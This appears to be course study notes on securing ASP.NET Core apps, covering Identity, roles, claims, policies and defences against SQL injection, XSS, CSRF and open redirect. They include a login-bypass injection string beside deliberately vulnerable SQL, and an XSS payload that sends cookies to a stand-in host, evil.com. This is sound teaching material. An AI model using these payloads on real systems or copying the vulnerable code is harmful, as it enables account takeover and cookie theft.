# Unit 8: Securing applications (5 hrs)

Prepare two things: role, claim and policy code, and the four attacks with their prevention.

## Authentication vs authorization

| Authentication | Authorization |
| --- | --- |
| Who are you? | What may you do? |
| Happens first | Happens after authentication |
| Password, OTP, token | Roles, claims, policies |
| Failure: 401 | Failure: 403 |

## ASP.NET Core Identity (Model B12)

Identity is a membership system for registration, login, password hashing, roles, claims, external logins and two-factor authentication.

**Steps**

1. Add `Microsoft.AspNetCore.Identity.EntityFrameworkCore`.
2. Inherit the context from `IdentityDbContext`.
3. Register Identity in `Program.cs`.
4. Add `UseAuthentication()` before `UseAuthorization()`.
5. Run the migration.
6. Use `UserManager` and `SignInManager` in a controller.

```csharp
// Context
public class AppDbContext : IdentityDbContext<IdentityUser>
{
    public AppDbContext(DbContextOptions<AppDbContext> o) : base(o) { }
}

// Program.cs
builder.Services.AddIdentity<IdentityUser, IdentityRole>()
    .AddEntityFrameworkStores<AppDbContext>()
    .AddDefaultTokenProviders();
// ...
app.UseAuthentication();
app.UseAuthorization();

// Login action
[HttpPost]
public async Task<IActionResult> Login(string email, string password)
{
    var r = await _signIn.PasswordSignInAsync(email, password, false, false);
    if (r.Succeeded) return RedirectToAction("Index", "Home");
    ModelState.AddModelError("", "Invalid login");
    return View();
}
```

## Roles, claims and policies (2079 B4, 2080 B8, 2081 B8)

- **Role:** a group a user belongs to, such as Admin.
- **Claim:** a name-value fact about the user, such as `Department = HR`.
- **Policy:** a named rule made of one or more requirements on roles, claims or custom logic.

| Roles | Policies |
| --- | --- |
| Check group membership only | Check roles, claims or custom rules |
| `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "HROnly")]` |
| Simple, coarse | Flexible, fine grained |
| Role names repeated in code | Rule defined once in `Program.cs` |

```csharp
// Assign a role and a claim
if (!await roleManager.RoleExistsAsync("Admin"))
    await roleManager.CreateAsync(new IdentityRole("Admin"));
await userManager.AddToRoleAsync(user, "Admin");
await userManager.AddClaimAsync(user, new Claim("Department", "HR"));

// Define policies in Program.cs
builder.Services.AddAuthorization(o =>
{
    o.AddPolicy("HROnly", p => p.RequireClaim("Department", "HR"));
    o.AddPolicy("AdminOnly", p => p.RequireRole("Admin"));
});

// Use a policy
[Authorize(Policy = "HROnly")]
public IActionResult Salary() { return View(); }
```

## Securing controllers and actions: admin article code (2082 B12)

- `[Authorize]` on a controller protects all its actions.
- `[Authorize(Roles = "Admin,Editor")]` means either role.
- Two stacked `[Authorize]` attributes mean both are required.
- `[AllowAnonymous]` opens one action to everyone.

```csharp
[Authorize(Roles = "Admin")]                    // only Admin
public class ArticleController : Controller
{
    private readonly AppDbContext _db;
    public ArticleController(AppDbContext db) { _db = db; }

    [AllowAnonymous]                            // everyone can read
    public IActionResult Index() { return View(_db.Articles.ToList()); }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Create(Article a)
    {
        if (!ModelState.IsValid) return View(a);
        _db.Articles.Add(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Update(Article a)
    {
        _db.Articles.Update(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Delete(int id)
    {
        var a = _db.Articles.Find(id);
        if (a == null) return NotFound();
        _db.Articles.Remove(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }
}
```

## The four attacks at a glance (2079 A2)

| Attack | What happens | Main prevention |
| --- | --- | --- |
| SQL injection | Input changes the SQL query | Parameterized queries, EF Core |
| XSS | Attacker's script runs in a victim's browser | Output encoding |
| CSRF | A logged-in user's browser sends an unwanted request | Anti-forgery token |
| Open redirect | A trusted link sends the user to a fake site | `Url.IsLocalUrl`, `LocalRedirect` |

For "vulnerabilities in web apps", also name broken authentication, sensitive data exposure and security misconfiguration.

## SQL injection (2078 A2, 2078 B10, 2079 B5, 2080 B7)

SQL injection happens when user input is joined directly into a SQL string.

**Causes:** string concatenation, no input validation, a database account with too many rights, and detailed error messages shown to users.

```csharp
// VULNERABLE
string sql = "SELECT * FROM Users WHERE Name='" + name + "' AND Pass='" + pass + "'";
```

**Scenario:** the attacker types `' OR '1'='1` as both name and password. The query becomes:

```sql
SELECT * FROM Users WHERE Name='' OR '1'='1' AND Pass='' OR '1'='1'
```

The condition is always true, so the attacker logs in without a password.

```csharp
// SAFE: parameters are treated as data, never as SQL
string sql = "SELECT * FROM Users WHERE Name=@n AND Pass=@p";
using SqlCommand cmd = new SqlCommand(sql, con);
cmd.Parameters.AddWithValue("@n", name);
cmd.Parameters.AddWithValue("@p", passHash);

// SAFE: EF Core parameterizes LINQ
var user = db.Users.FirstOrDefault(u => u.Name == name);
```

**Prevention:** parameterized queries, an ORM, parameterized stored procedures, input validation, a least-privilege database account, and generic error messages. Store password hashes, never plain passwords.

## Cross-site scripting, XSS (2079 A2, 2082 B9)

XSS injects a script into a page that other users open. Types: stored, reflected and DOM-based.

**Case:** an attacker posts this comment on a blog. Every visitor's browser runs it and sends their cookie to the attacker.

```html
<script>location='http://evil.com?c=' + document.cookie</script>
```

**How ASP.NET Core defends (output encoding):** Razor encodes every `@` expression. `<` becomes `&lt;` and `>` becomes `&gt;`, so the browser shows the script as text and does not run it.

```html
<p>@Model.Comment</p>              @* safe: encoded *@
<p>@Html.Raw(Model.Comment)</p>    @* dangerous: not encoded *@
```

- Avoid `Html.Raw` on user input.
- Use `HtmlEncoder`, `JavaScriptEncoder` and `UrlEncoder` when encoding in code.
- Validate input.
- Set cookies to `HttpOnly`.
- Add a Content Security Policy header.

## Cross-site request forgery, CSRF (2080 B12)

CSRF tricks a logged-in user's browser into sending a request the user did not intend. It works because cookies are sent automatically.

**Example:** a user logged in to a bank opens an attacker's page that auto-submits a hidden transfer form to the bank.

**Prevention:** the server puts a secret token in the form and checks it on POST. The attacker's page cannot know the token.

```html
<form asp-action="Transfer" method="post"> ... </form>   @* token added automatically *@
```

```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Transfer(int amount) { return View(); }
```

Also use `SameSite` cookies, and never change data on GET.

## Open redirect (2078 B4, 2078 B12, 2081 B11)

An open redirect occurs when an app redirects to a URL taken from the request without checking it.

**Example:** `https://bank.com/login?returnUrl=http://bannk.com/login`. After a real login, the user lands on a fake page that asks for the password again.

```csharp
public IActionResult RedirectAfterLogin(string returnUrl)
{
    if (Url.IsLocalUrl(returnUrl)) return Redirect(returnUrl);
    return RedirectToAction("Index", "Home");
}
```

`LocalRedirect(returnUrl)` also works. It throws an exception if the URL is not local.
